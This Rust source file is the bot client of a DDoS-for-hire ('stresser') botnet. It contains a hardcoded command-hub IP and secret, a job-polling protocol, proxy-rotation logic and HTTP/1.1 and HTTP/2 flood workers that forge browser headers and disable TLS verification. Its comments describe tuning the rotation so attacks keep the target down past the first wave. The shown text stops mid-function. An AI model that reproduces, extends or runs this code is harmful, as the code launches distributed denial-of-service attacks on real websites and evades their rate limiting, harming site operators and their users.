//! stresser.cv raw TCP bot â€” Rust edition.
//!
//! Connects OUTBOUND to the coordinator on the same port as the HTTP API:
//!   bot -> hub : BOT <secret> <bot_id> [geo]
//!   hub -> bot : OK <id>
//!   bot -> hub : POLL      hub -> JOB <json> | NONE | STOP <id> | PONG
//!
//! Each request is tunnelled through a proxy from proxi.txt (http / socks4 /
//! socks5) and carries browser-like headers, so the target sees many IPs.

use std::collections::HashMap;
use std::sync::atomic::{AtomicBool, AtomicU32, AtomicU64, AtomicUsize, Ordering};
use std::sync::Arc;
use std::time::{SystemTime, UNIX_EPOCH};

use rustls::client::danger::{HandshakeSignatureValid, ServerCertVerified, ServerCertVerifier};
use rustls::pki_types::{CertificateDer, ServerName, UnixTime};
use rustls::{ClientConfig, DigitallySignedStruct, Error as TlsError, SignatureScheme};
use tokio::io::{AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt, BufReader};
use tokio::io::AsyncBufReadExt;
use tokio::net::TcpStream;
use tokio::sync::Mutex;
use tokio::time::{sleep, timeout, Duration, Instant};
use tokio_rustls::TlsConnector;

/// Shared, hot-swappable proxy pool. The hub can push a new list at any time
/// (`PROXY <b64>`) and every new request picks from the fresh pool without a
/// restart. Old in-flight sessions keep the old snapshot until they finish.
type PoolHandle = Arc<std::sync::RwLock<Arc<Pool>>>;

fn pool_snapshot(h: &PoolHandle) -> Arc<Pool> {
    h.read().map(|g| g.clone()).unwrap_or_else(|e| e.into_inner().clone())
}

// ------------------------------------------------------------------ config

#[derive(Clone)]
struct Cfg {
    hub_host: String,
    hub_port: u16,
    secret: String,
    bot_id: String,
    geo: String,
    proxy_file: String,
    slot_factor: usize,
    max_conns: usize,
    h2_streams: usize,
    /// Max requests one proxy IP may carry per job before it is rotated out.
    /// Small value = every IP only sends a handful of requests (spread load).
    max_reqs_per_proxy: u32,
    /// Hard cap on how long one h2 session may stay on a single proxy.
    session_max_ms: u64,
    req_timeout_ms: u64,
    cooldown_ms: u64,
}

fn env_or(k: &str, d: &str) -> String {
    std::env::var(k).unwrap_or_else(|_| d.to_string())
}

impl Cfg {
    fn load() -> Cfg {
        let hostname = std::env::var("HOSTNAME").unwrap_or_else(|_| "node".to_string());
        let bot_id = env_or("BOT_ID", &format!("rust-{}", hostname.to_lowercase()));
        Cfg {
            hub_host: env_or("HUB_HOST", "38.58.180.134"),
            hub_port: env_or("HUB_PORT", "3202").parse().unwrap_or(3202),
            secret: env_or(
                "HUB_SECRET",
                "c0de02b9e9c31166c5d93479606d00dbb923e28a64c3b533554d9e6f35713788",
            ),
            bot_id,
            geo: env_or("BOT_GEO", "ID"),
            proxy_file: env_or("PROXY_FILE", "proxi.txt"),
            slot_factor: env_or("SLOT_FACTOR", "32").parse().unwrap_or(32),
            max_conns: env_or("MAX_CONNS", "384").parse().unwrap_or(384),
            h2_streams: env_or("H2_STREAMS", "16").parse().unwrap_or(16),
            // Smart proxy rotation: each proxy IP serves at most this many
            // requests for a job, then the next IP takes over.
            max_reqs_per_proxy: env_or("MAX_REQS_PER_PROXY", "6").parse().unwrap_or(6),
            session_max_ms: env_or("SESSION_MAX_MS", "45000").parse().unwrap_or(45000),
            req_timeout_ms: env_or("REQ_TIMEOUT_MS", "10000").parse().unwrap_or(10000),
            cooldown_ms: env_or("PROXY_COOLDOWN_MS", "120000").parse().unwrap_or(120000),
        }
    }
}

// ------------------------------------------------------------------ logging

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

// Simple epoch formatter: only used for log lines, no external crates.
fn stamp() -> String {
    let ms = now_ms();
    format!("t+{}.{:03}s", ms / 1000 % 100000, ms % 1000)
}

macro_rules! logln {
    ($($a:tt)*) => {{
        eprintln!("[{}] {}", stamp(), format!($($a)*));
    }};
}

// ------------------------------------------------------------------ rng

struct Rng(u64);

impl Rng {
    fn new(seed: u64) -> Rng {
        let s = seed ^ 0x9E37_79B9_7F4A_7C15;
        Rng(if s == 0 { 0x2545_F491_4F6C_DD1D } else { s })
    }
    fn next(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        self.0 = x;
        x
    }
    fn pick<'a, T>(&mut self, v: &'a [T]) -> &'a T {
        &v[(self.next() % v.len() as u64) as usize]
    }
}

static RNG_SEQ: AtomicU64 = AtomicU64::new(1);
fn rng() -> Rng {
    Rng::new(now_ms() ^ (RNG_SEQ.fetch_add(1, Ordering::Relaxed) << 21))
}

// ------------------------------------------------------------------ proxies

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Scheme {
    Http,
    Socks5,
    Socks4,
}

struct Proxy {
    scheme: Scheme,
    host: String,
    port: u16,
    auth: Option<String>,
    fails: AtomicU32,
    cool_until: AtomicU64,
    ok: AtomicU64,
    /// Requests still allowed on this proxy before it rotates out.
    /// 0 means "unlimited" (smart rotation disabled).
    budget: AtomicU32,
    /// Total requests already sent through this proxy (stats).
    used: AtomicU64,
}

struct Pool {
    list: Vec<Proxy>,
    idx: AtomicUsize,
    cooldown_ms: u64,
}

fn parse_proxy(line: &str) -> Option<(Scheme, String, u16, Option<String>)> {
    let raw = line.trim();
    if raw.is_empty() || raw.starts_with('#') {
        return None;
    }
    let mut scheme = Scheme::Http;
    let mut s = raw;
    for (p, sch) in [
        ("socks5://", Scheme::Socks5),
        ("socks5h://", Scheme::Socks5),
        ("socks4a://", Scheme::Socks4),
        ("socks4://", Scheme::Socks4),
        ("http://", Scheme::Http),
        ("https://", Scheme::Http),
    ] {
        if let Some(rest) = s.strip_prefix(p) {
            scheme = sch;
            s = rest;
            break;
        }
    }
    let mut auth: Option<String> = None;
    if let Some(at) = s.rfind('@') {
        auth = Some(s[..at].to_string());
        s = &s[at + 1..];
    }
    if auth.is_none() {
        let parts: Vec<&str> = s.split(':').collect();
        if parts.len() == 4 {
            auth = Some(format!("{}:{}", parts[2], parts[3]));
            s = &s[..parts[0].len() + 1 + parts[1].len()];
        }
    }
    let (h, p) = s.split_once(':')?;
    let port: u16 = p.trim().parse().ok()?;
    if h.is_empty() || port == 0 {
        return None;
    }
    Some((scheme, h.to_string(), port, auth))
}

impl Pool {
    fn load(path: &str, cooldown_ms: u64) -> Pool {
        let txt = std::fs::read_to_string(path).unwrap_or_default();
        Pool::parse(&txt, cooldown_ms, path)
    }

    fn parse(txt: &str, cooldown_ms: u64, src: &str) -> Pool {
        let mut seen = std::collections::HashSet::new();
        let mut list = Vec::new();
        let (mut h, mut s5, mut s4) = (0usize, 0usize, 0usize);
        for line in txt.lines() {
            if let Some((scheme, host, port, auth)) = parse_proxy(line) {
                let key = format!("{:?}:{}:{}", scheme, host, port);
                if !seen.insert(key) {
                    continue;
                }
                match scheme {
                    Scheme::Http => h += 1,
                    Scheme::Socks5 => s5 += 1,
                    Scheme::Socks4 => s4 += 1,
                }
                list.push(Proxy {
                    scheme,
                    host,
                    port,
                    auth,
                    fails: AtomicU32::new(0),
                    cool_until: AtomicU64::new(0),
                    ok: AtomicU64::new(0),
                    budget: AtomicU32::new(0),
                    used: AtomicU64::new(0),
                });
            }
        }
        logln!(
            "proxies loaded: {} (http={} socks5={} socks4={}) from {}",
            list.len(),
            h,
            s5,
            s4,
            src
        );
        Pool {
            list,
            idx: AtomicUsize::new(0),
            cooldown_ms,
        }
    }

    fn pick(&self) -> Option<&Proxy> {
        let n = self.list.len();
        if n == 0 {
            return None;
        }
        let now = now_ms();
        let start = self.idx.fetch_add(1, Ordering::Relaxed);
        for i in 0..n {
            let p = &self.list[(start + i) % n];
            if p.cool_until.load(Ordering::Relaxed) <= now {
                return Some(p);
            }
        }
        self.idx.fetch_add(1, Ordering::Relaxed);
        Some(&self.list[(start + 1) % n])
    }

    /// Pick a proxy that still has budget for another request. When every
    /// proxy is exhausted for the current job we hand out the next one anyway
    /// so the job never stalls (budget is a soft cap).
    fn pick_for_request(&self, max_reqs: u32) -> Option<&Proxy> {
        let n = self.list.len();
        if n == 0 {
            return None;
        }
        let now = now_ms();
        let start = self.idx.fetch_add(1, Ordering::Relaxed);
        for i in 0..n {
            let p = &self.list[(start + i) % n];
            if p.cool_until.load(Ordering::Relaxed) > now {
                continue;
            }
            let used = p.used.load(Ordering::Relaxed);
            if max_reqs == 0 || used < max_reqs as u64 {
                return Some(p);
            }
        }
        // All live proxies hit their per-proxy budget: start a fresh round
        // instead of hammering the same IPs past quota. Without this, long
        // attacks (> the first pool sweep) went silent once the cycle was
        // spent — every proxy kept `used >= max_reqs` and we stopped spreading
        // load, so the target recovered after the first wave (~22 min).
        for p in &self.list {
            if p.cool_until.load(Ordering::Relaxed) <= now {
                p.used.store(0, Ordering::Relaxed);
            }
        }
        // Pick the least-used live proxy (after the reset above they are all
        // 0, so this is just round-robin). If every proxy is cooling down,
        // take the one that recovers soonest.
        let mut best: Option<&Proxy> = None;
        for i in 0..n {
            let p = &self.list[(start + i) % n];
            if p.cool_until.load(Ordering::Relaxed) > now {
                continue;
            }
            match best {
                None => best = Some(p),
                Some(b) => {
                    if p.used.load(Ordering::Relaxed) < b.used.load(Ordering::Relaxed) {
                        best = Some(p);
                    }
                }
            }
        }
        if best.is_some() {
            return best;
        }
        let mut soonest = &self.list[start % n];
        for p in &self.list {
            if p.cool_until.load(Ordering::Relaxed) < soonest.cool_until.load(Ordering::Relaxed) {
                soonest = p;
            }
        }
        Some(soonest)
    }

    /// Count one request against the proxy at `idx` and report whether it just
    /// hit its per-job budget (caller should rotate next time).
    fn consume(&self, idx: usize, max_reqs: u32) -> bool {
        let Some(p) = self.list.get(idx) else {
            return false;
        };
        let used = p.used.fetch_add(1, Ordering::Relaxed) + 1;
        max_reqs > 0 && used >= max_reqs as u64
    }

    fn index_of(&self, p: &Proxy) -> usize {
        (p as *const Proxy as usize - self.list.as_ptr() as usize) / std::mem::size_of::<Proxy>()
    }

    fn fail(&self, p: &Proxy) {
        let f = p.fails.fetch_add(1, Ordering::Relaxed) + 1;
        // Short first cooldown, backing off on repeated failures (capped at
        // the configured ceiling). A single success resets `fails` via ok(),
        // so healthy proxies decay back to the short cooldown.
        let base = self.cooldown_ms.min(15_000).max(1_000);
        let wait = base
            .saturating_mul(1u64 << (f - 1).min(4))
            .min(self.cooldown_ms.max(base));
        p.cool_until.store(now_ms() + wait, Ordering::Relaxed);
    }

    fn ok(&self, p: &Proxy) {
        p.fails.store(0, Ordering::Relaxed);
        p.ok.fetch_add(1, Ordering::Relaxed);
    }

    fn alive(&self) -> usize {
        let now = now_ms();
        self.list
            .iter()
            .filter(|p| p.cool_until.load(Ordering::Relaxed) <= now)
            .count()
    }
}

// ------------------------------------------------------------------ base64

/// Minimal base64 decoder (standard alphabet, padding optional). Returns None
/// if the input contains an invalid character.
fn base64_decode(s: &str) -> Option<Vec<u8>> {
    #[inline]
    fn val(c: u8) -> Option<u8> {
        match c {
            b'A'..=b'Z' => Some(c - b'A'),
            b'a'..=b'z' => Some(c - b'a' + 26),
            b'0'..=b'9' => Some(c - b'0' + 52),
            b'+' | b'-' => Some(62),
            b'/' | b'_' => Some(63),
            _ => None,
        }
    }
    let bytes: Vec<u8> = s.bytes().filter(|c| !c.is_ascii_whitespace()).collect();
    let mut out = Vec::with_capacity(bytes.len() * 3 / 4);
    let mut acc: u32 = 0;
    let mut bits = 0u32;
    for c in bytes {
        if c == b'=' {
            break;
        }
        let v = val(c)? as u32;
        acc = (acc << 6) | v;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
            acc &= (1 << bits) - 1;
        }
    }
    Some(out)
}

// ------------------------------------------------------------------ tls

#[derive(Debug)]
struct NoVerify;

impl ServerCertVerifier for NoVerify {
    fn verify_server_cert(
        &self,
        _e: &CertificateDer<'_>,
        _i: &[CertificateDer<'_>],
        _n: &ServerName<'_>,
        _o: &[u8],
        _t: UnixTime,
    ) -> Result<ServerCertVerified, TlsError> {
        Ok(ServerCertVerified::assertion())
    }
    fn verify_tls12_signature(
        &self,
        _m: &[u8],
        _c: &CertificateDer<'_>,
        _d: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, TlsError> {
        Ok(HandshakeSignatureValid::assertion())
    }
    fn verify_tls13_signature(
        &self,
        _m: &[u8],
        _c: &CertificateDer<'_>,
        _d: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, TlsError> {
        Ok(HandshakeSignatureValid::assertion())
    }
    fn supported_verify_schemes(&self) -> Vec<SignatureScheme> {
        vec![
            SignatureScheme::RSA_PKCS1_SHA256,
            SignatureScheme::RSA_PKCS1_SHA384,
            SignatureScheme::RSA_PKCS1_SHA512,
            SignatureScheme::ECDSA_NISTP256_SHA256,
            SignatureScheme::ECDSA_NISTP384_SHA384,
            SignatureScheme::ECDSA_NISTP521_SHA512,
            SignatureScheme::RSA_PSS_SHA256,
            SignatureScheme::RSA_PSS_SHA384,
            SignatureScheme::RSA_PSS_SHA512,
            SignatureScheme::ED25519,
        ]
    }
}

fn tls_connector(h2: bool) -> TlsConnector {
    let mut cfg = ClientConfig::builder()
        .dangerous()
        .with_custom_certificate_verifier(Arc::new(NoVerify))
        .with_no_client_auth();
    cfg.alpn_protocols = if h2 {
        vec![b"h2".to_vec()]
    } else {
        vec![b"http/1.1".to_vec()]
    };
    TlsConnector::from(Arc::new(cfg))
}

// ------------------------------------------------------------------ streams

trait Rw: AsyncRead + AsyncWrite + Unpin + Send {}
impl<T: AsyncRead + AsyncWrite + Unpin + Send> Rw for T {}

type Stream = Box<dyn Rw>;

// ------------------------------------------------------------------ headers

const UAS: [&str; 4] = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
];
const CH_UA: [&str; 2] = [
    "\"Google Chrome\";v=\"131\", \"Chromium\";v=\"131\", \"Not_A Brand\";v=\"24\"",
    "\"Google Chrome\";v=\"130\", \"Chromium\";v=\"130\", \"Not_A Brand\";v=\"24\"",
];
const ACCEPT: [&str; 2] = [
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
];
const REFS: [&str; 4] = [
    "https://www.google.com/",
    "https://www.bing.com/",
    "https://duckduckgo.com/",
    "https://t.co/",
];

fn lang_for(geo: &str) -> &'static str {
    match geo.to_ascii_uppercase().as_str() {
        "ID" => "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7",
        "SG" => "en-SG,en;q=0.9,zh;q=0.8",
        "RU" => "ru-RU,ru;q=0.9,en;q=0.8",
        "DE" => "de-DE,de;q=0.9,en;q=0.8",
        "JP" => "ja-JP,ja;q=0.9,en-US;q=0.8,en;q=0.7",
        "UA" => "uk-UA,uk;q=0.9,en;q=0.8",
        _ => "en-US,en;q=0.9",
    }
}

// ------------------------------------------------------------------ job json

fn json_get(body: &str, key: &str) -> Option<String> {
    let needle = format!("\"{}\"", key);
    let mut from = 0usize;
    while let Some(rel) = body[from..].find(&needle) {
        let idx = from + rel;
        let after = &body[idx + needle.len()..];
        let rest = after.trim_start();
        if !rest.starts_with(':') {
            from = idx + needle.len();
            continue;
        }
        let val = rest[1..].trim_start();
        if val.starts_with('"') {
            let mut out = String::new();
            let mut esc = false;
            for c in val[1..].chars() {
                if esc {
                    match c {
                        'n' => out.push('\n'),
                        'r' => out.push('\r'),
                        't' => out.push('\t'),
                        'u' => {}
                        other => out.push(other),
                    }
                    esc = false;
                } else if c == '\\' {
                    esc = true;
                } else if c == '"' {
                    return Some(out);
                } else {
                    out.push(c);
                }
            }
            return Some(out);
        }
        let end = val
            .find(|c: char| c == ',' || c == '}' || c == ']' || c.is_whitespace())
            .unwrap_or(val.len());
        let tok = &val[..end];
        if tok.is_empty() || tok == "null" {
            return None;
        }
        return Some(tok.to_string());
    }
    None
}

fn json_num(body: &str, key: &str) -> Option<f64> {
    json_get(body, key).and_then(|v| v.parse().ok())
}

fn json_str(body: &str, key: &str) -> String {
    json_get(body, key).unwrap_or_default()
}

// ------------------------------------------------------------------ jobs

struct Job {
    id: String,
    ver: String,
    host: String,
    port: u16,
    tls: bool,
    path: String,
    method: String,
    headers_extra: String,
    postdata: String,
    geo: String,
    ua: String,
    cookie: String,
    referer: String,
    acceptlang: String,
}

struct JobRt {
    stop: AtomicBool,
    ok: AtomicU64,
    err: AtomicU64,
    deadline: Instant,
    time_secs: u64,
    rate: f64,
    job_concurrent: usize,
    job: Arc<Job>,
}

fn job_from_json(body: &str, cfg: &Cfg) -> Option<Arc<JobRt>> {
    let id = json_str(body, "id");
    let target = json_get(body, "target").or_else(|| json_get(body, "host"))?;
    if target.is_empty() {
        return None;
    }
    let (tls, host, port, path) = parse_target(&target)?;
    let time_secs = json_num(body, "time").unwrap_or(10.0).max(1.0) as u64;
    let concurrent = json_num(body, "concurrent").unwrap_or(1.0).max(1.0) as usize;
    let rate = json_num(body, "rate").unwrap_or(0.0);
    let job = Job {
        id: if id.is_empty() { "job".to_string() } else { id },
        ver: {
            let v = json_str(body, "ver");
            if v.is_empty() { "1".to_string() } else { v }
        },
        host,
        port,
        tls,
        path,
        method: {
            let m = json_str(body, "httpmethod");
            if m.is_empty() { "GET".to_string() } else { m.to_uppercase() }
        },
        headers_extra: json_str(body, "header"),
        postdata: json_str(body, "postdata"),
        geo: {
            let g = json_str(body, "geo");
            if g.is_empty() { cfg.geo.clone() } else { g }
        },
        ua: json_str(body, "ua"),
        cookie: json_str(body, "cookie"),
        referer: json_str(body, "referer"),
        acceptlang: json_str(body, "acceptlang"),
    };
    Some(Arc::new(JobRt {
        stop: AtomicBool::new(false),
        ok: AtomicU64::new(0),
        err: AtomicU64::new(0),
        deadline: Instant::now() + Duration::from_secs(time_secs),
        time_secs,
        rate,
        job_concurrent: concurrent,
        job: Arc::new(job),
    }))
}

fn parse_target(raw: &str) -> Option<(bool, String, u16, String)> {
    let s = if raw.contains("://") {
        raw.to_string()
    } else {
        format!("http://{}", raw)
    };
    let (scheme, rest) = s.split_once("://")?;
    let tls = scheme.eq_ignore_ascii_case("https");
    let (hostport, path) = match rest.find('/') {
        Some(i) => (&rest[..i], &rest[i..]),
        None => (rest, "/"),
    };
    let (host, port) = match hostport.rsplit_once(':') {
        Some((h, p)) if p.chars().all(|c| c.is_ascii_digit()) => {
            (h.to_string(), p.parse::<u16>().unwrap_or(80))
        }
        _ => (hostport.to_string(), if tls { 443 } else { 80 }),
    };
    if host.is_empty() {
        return None;
    }
    Some((tls, host, port, path.to_string()))
}

async fn tunnel(
    proxy: &Proxy,
    host: &str,
    port: u16,
    tls: bool,
    to: Duration,
    h2: bool,
) -> Result<Stream, String> {
    let sock = timeout(to, TcpStream::connect((proxy.host.as_str(), proxy.port)))
        .await
        .map_err(|_| "proxy connect timeout".to_string())?
        .map_err(|e| format!("proxy connect: {e}"))?;
    let sock = match proxy.scheme {
        Scheme::Http => {
            if tls {
                http_connect(sock, host, port, proxy.auth.as_deref(), to).await?
            } else {
                sock
            }
        }
        Scheme::Socks5 => socks5(sock, host, port, proxy.auth.as_deref(), to).await?,
        Scheme::Socks4 => socks4(sock, host, port, to).await?,
    };
    if tls {
        let name = ServerName::try_from(host.to_string()).map_err(|_| "bad sni".to_string())?;
        let stream = timeout(to, tls_connector(h2).connect(name, sock))
            .await
            .map_err(|_| "tls timeout".to_string())?
            .map_err(|e| format!("tls: {e}"))?;
        Ok(Box::new(stream))
    } else {
        Ok(Box::new(sock))
    }
}

async fn http_connect(
    mut sock: TcpStream,
    host: &str,
    port: u16,
    auth: Option<&str>,
    to: Duration,
) -> Result<TcpStream, String> {
    let hp = format!("{host}:{port}");
    let mut req = format!("CONNECT {hp} HTTP/1.1\r\nHost: {hp}\r\n");
    if let Some(a) = auth {
        req.push_str(&format!("Proxy-Authorization: Basic {}\r\n", b64(a.as_bytes())));
    }
    req.push_str("Proxy-Connection: keep-alive\r\n\r\n");
    sock.write_all(req.as_bytes())
        .await
        .map_err(|e| format!("proxy write: {e}"))?;
    let mut buf = Vec::with_capacity(256);
    let mut tmp = [0u8; 256];
    loop {
        let n = timeout(to, sock.read(&mut tmp))
            .await
            .map_err(|_| "proxy read timeout".to_string())?
            .map_err(|e| format!("proxy read: {e}"))?;
        if n == 0 {
            return Err("proxy closed".into());
        }
        buf.extend_from_slice(&tmp[..n]);
        if buf.windows(4).any(|w| w == b"\r\n\r\n") {
            break;
        }
        if buf.len() > 8192 {
            return Err("proxy reply too large".into());
        }
    }
    let head = String::from_utf8_lossy(&buf).to_string();
    let status = head.lines().next().unwrap_or("");
    if status.contains(" 200") {
        Ok(sock)
    } else {
        Err(format!("connect refused: {status}"))
    }
}

async fn socks5(
    mut sock: TcpStream,
    host: &str,
    port: u16,
    auth: Option<&str>,
    to: Duration,
) -> Result<TcpStream, String> {
    let want_auth = auth.is_some();
    let greet: &[u8] = if want_auth {
        &[0x05, 0x02, 0x00, 0x02]
    } else {
        &[0x05, 0x01, 0x00]
    };
    sock.write_all(greet).await.map_err(|e| e.to_string())?;
    let mut b2 = [0u8; 2];
    timeout(to, sock.read_exact(&mut b2))
        .await
        .map_err(|_| "socks5 hello timeout".to_string())?
        .map_err(|e| e.to_string())?;
    if b2[0] != 0x05 {
        return Err("socks5 bad version".into());
    }
    match b2[1] {
        0x00 => {}
        0x02 => {
            let a = auth.ok_or("socks5 wants auth")?;
            let (u, p) = a.split_once(':').unwrap_or((a, ""));
            let mut msg = vec![0x01, u.len() as u8];
            msg.extend_from_slice(u.as_bytes());
            msg.push(p.len() as u8);
            msg.extend_from_slice(p.as_bytes());
            sock.write_all(&msg).await.map_err(|e| e.to_string())?;
            let mut br = [0u8; 2];
            timeout(to, sock.read_exact(&mut br))
                .await
                .map_err(|_| "socks5 auth timeout".to_string())?
                .map_err(|e| e.to_string())?;
            if br[1] != 0x00 {
                return Err("socks5 auth rejected".into());
            }
        }
        _ => return Err("socks5 auth unsupported".into()),
    }
    let hb = host.as_bytes();
    let mut req = vec![0x05, 0x01, 0x00, 0x03, hb.len() as u8];
    req.extend_from_slice(hb);
    req.push((port >> 8) as u8);
    req.push((port & 0xff) as u8);
    sock.write_all(&req).await.map_err(|e| e.to_string())?;
    let mut head = [0u8; 4];
    timeout(to, sock.read_exact(&mut head))
        .await
        .map_err(|_| "socks5 reply timeout".to_string())?
        .map_err(|e| e.to_string())?;
    if head[1] != 0x00 {
        return Err(format!("socks5 code {}", head[1]));
    }
    let skip = match head[3] {
        0x01 => 4,
        0x04 => 16,
        0x03 => {
            let mut l = [0u8; 1];
            sock.read_exact(&mut l).await.map_err(|e| e.to_string())?;
            l[0] as usize
        }
        _ => return Err("socks5 bad atyp".into()),
    };
    let mut rest = vec![0u8; skip + 2];
    timeout(to, sock.read_exact(&mut rest))
        .await
        .map_err(|_| "socks5 tail timeout".to_string())?
        .map_err(|e| e.to_string())?;
    Ok(sock)
}

async fn socks4(mut sock: TcpStream, host: &str, port: u16, to: Duration) -> Result<TcpStream, String> {
    let addr = timeout(to, tokio::net::lookup_host((host, port)))
        .await
        .map_err(|_| "dns timeout".to_string())?
        .map_err(|e| format!("dns: {e}"))?
        .find(|a| a.is_ipv4())
        .ok_or("no ipv4")?;
    let ip = match addr.ip() {
        std::net::IpAddr::V4(v4) => v4.octets(),
        _ => return Err("no ipv4".into()),
    };
    let req = [
        0x04,
        0x01,
        (port >> 8) as u8,
        (port & 0xff) as u8,
        ip[0],
        ip[1],
        ip[2],
        ip[3],
        0x00,
    ];
    sock.write_all(&req).await.map_err(|e| e.to_string())?;
    let mut b = [0u8; 8];
    timeout(to, sock.read_exact(&mut b))
        .await
        .map_err(|_| "socks4 reply timeout".to_string())?
        .map_err(|e| e.to_string())?;
    if b[1] != 0x5a {
        return Err("socks4 rejected".into());
    }
    Ok(sock)
}

fn b64(input: &[u8]) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in input.chunks(3) {
        let b = [
            chunk[0],
            *chunk.get(1).unwrap_or(&0),
            *chunk.get(2).unwrap_or(&0),
        ];
        let n = ((b[0] as u32) << 16) | ((b[1] as u32) << 8) | b[2] as u32;
        out.push(T[(n >> 18) as usize & 63] as char);
        out.push(T[(n >> 12) as usize & 63] as char);
        out.push(if chunk.len() > 1 {
            T[(n >> 6) as usize & 63] as char
        } else {
            '='
        });
        out.push(if chunk.len() > 2 {
            T[n as usize & 63] as char
        } else {
            '='
        });
    }
    out
}

fn build_request(job: &Job) -> Vec<u8> {
    let mut r = rng();
    let ua = if job.ua.is_empty()
        || matches!(job.ua.as_str(), "random" | "off" | "none")
    {
        *r.pick(&UAS)
    } else {
        job.ua.as_str()
    };
    let lang = if job.acceptlang.is_empty() {
        lang_for(&job.geo)
    } else {
        job.acceptlang.as_str()
    };
    let mut head = format!(
        "{} {} HTTP/1.1\r\nHost: {}\r\nConnection: keep-alive\r\nCache-Control: max-age=0\r\n\
         sec-ch-ua: {}\r\nsec-ch-ua-mobile: ?0\r\nsec-ch-ua-platform: \"Windows\"\r\n\
         Upgrade-Insecure-Requests: 1\r\nUser-Agent: {}\r\nAccept: {}\r\n\
         Sec-Fetch-Site: none\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-User: ?1\r\n\
         Sec-Fetch-Dest: document\r\nAccept-Encoding: gzip, deflate, br\r\nAccept-Language: {}\r\n",
        job.method,
        job.path,
        job.host,
        r.pick(&CH_UA),
        ua,
        r.pick(&ACCEPT),
        lang
    );
    let referer = if job.referer.is_empty()
        || matches!(job.referer.as_str(), "random" | "off" | "none")
    {
        *r.pick(&REFS)
    } else {
        job.referer.as_str()
    };
    if !referer.is_empty() {
        head.push_str(&format!("Referer: {}\r\n", referer));
    }
    if job.cookie == "random" {
        head.push_str(&format!("Cookie: sessionid={:016x}\r\n", r.next()));
    } else if !job.cookie.is_empty() && !matches!(job.cookie.as_str(), "off" | "none") {
        head.push_str(&format!("Cookie: {}\r\n", job.cookie));
    }
    for line in job.headers_extra.replace('\r', "\n").split('\n') {
        let l = line.trim();
        if l.is_empty() || l.to_ascii_lowercase().starts_with("host:") {
            continue;
        }
        head.push_str(l);
        head.push_str("\r\n");
    }
    if !job.postdata.is_empty() {
        head.push_str("Content-Type: application/x-www-form-urlencoded\r\n");
        head.push_str(&format!("Content-Length: {}\r\n", job.postdata.len()));
    }
    head.push_str("\r\n");
    head.push_str(&job.postdata);
    head.into_bytes()
}

async fn one_request(rt: &JobRt, pool: &Pool, cfg: &Cfg) -> Result<(), String> {
    let p = pool.pick_for_request(cfg.max_reqs_per_proxy).ok_or("no proxies")?;
    let p_idx = pool.index_of(p);
    pool.consume(p_idx, cfg.max_reqs_per_proxy);
    let to = Duration::from_millis(cfg.req_timeout_ms);
    let job = &rt.job;
    let res: Result<(), String> = async {
        let mut stream = tunnel(p, &job.host, job.port, job.tls, to, false).await?;
        let req = build_request(job);
        timeout(to, stream.write_all(&req))
            .await
            .map_err(|_| "write timeout".to_string())?
            .map_err(|e| format!("write: {e}"))?;
        let mut buf = [0u8; 512];
        let n = timeout(to, stream.read(&mut buf))
            .await
            .map_err(|_| "read timeout".to_string())?
            .map_err(|e| format!("read: {e}"))?;
        if n == 0 {
            return Err("closed".into());
        }
        Ok(())
    }
    .await;
    match res {
        Ok(()) => {
            pool.ok(p);
            Ok(())
        }
        Err(e) => {
            pool.fail(p);
            Err(e)
        }
    }
}

async fn run_job(rt: Arc<JobRt>, pool: PoolHandle, cfg: Arc<Cfg>) {
    let conc = rt.job_concurrent.max(1);
    let conns = conc
        .saturating_mul(cfg.slot_factor.max(1))
        .min(cfg.max_conns)
        .max(conc);
    let h2 = rt.job.ver == "2";
    let streams = if h2 { cfg.h2_streams.max(1) } else { 1 };
    let total_workers = conns.saturating_mul(streams).max(1);
    let interval_ms = if rt.rate > 0.0 {
        ((total_workers as f64 * 1000.0) / rt.rate) as u64
    } else {
        0
    };
    logln!(
        "job {} -> {}{} t={}s c={} r={} conns={} streams={} ver={}",
        &rt.job.id[..rt.job.id.len().min(8)],
        rt.job.host,
        rt.job.path,
        rt.time_secs,
        conc,
        rt.rate,
        conns,
        streams,
        rt.job.ver
    );
    let mut handles = Vec::new();
    for _ in 0..conns {
        let rt2 = rt.clone();
        let pool2 = pool.clone();
        let cfg2 = cfg.clone();
        let interval2 = interval_ms;
        handles.push(tokio::spawn(async move {
            if h2 {
                // Each h2 session is one TLS connection carrying `H2_STREAMS`
                // multiplexed requests at a time.
                while !rt2.stop.load(Ordering::Relaxed) && Instant::now() < rt2.deadline {
                    if h2_session(rt2.clone(), pool2.clone(), cfg2.clone(), interval2).await.is_err() {
                        sleep(Duration::from_millis(50)).await;
                    }
                }
            } else {
                while !rt2.stop.load(Ordering::Relaxed) && Instant::now() < rt2.deadline {
                    let snap = pool_snapshot(&pool2);
                    match one_request(&rt2, &snap, &cfg2).await {
                        Ok(()) => {
                            rt2.ok.fetch_add(1, Ordering::Relaxed);
                        }
                        Err(_) => {
                            rt2.err.fetch_add(1, Ordering::Relaxed);
                        }
                    }
                    if interval2 > 0 {
                        sleep(Duration::from_millis(interval2)).await;
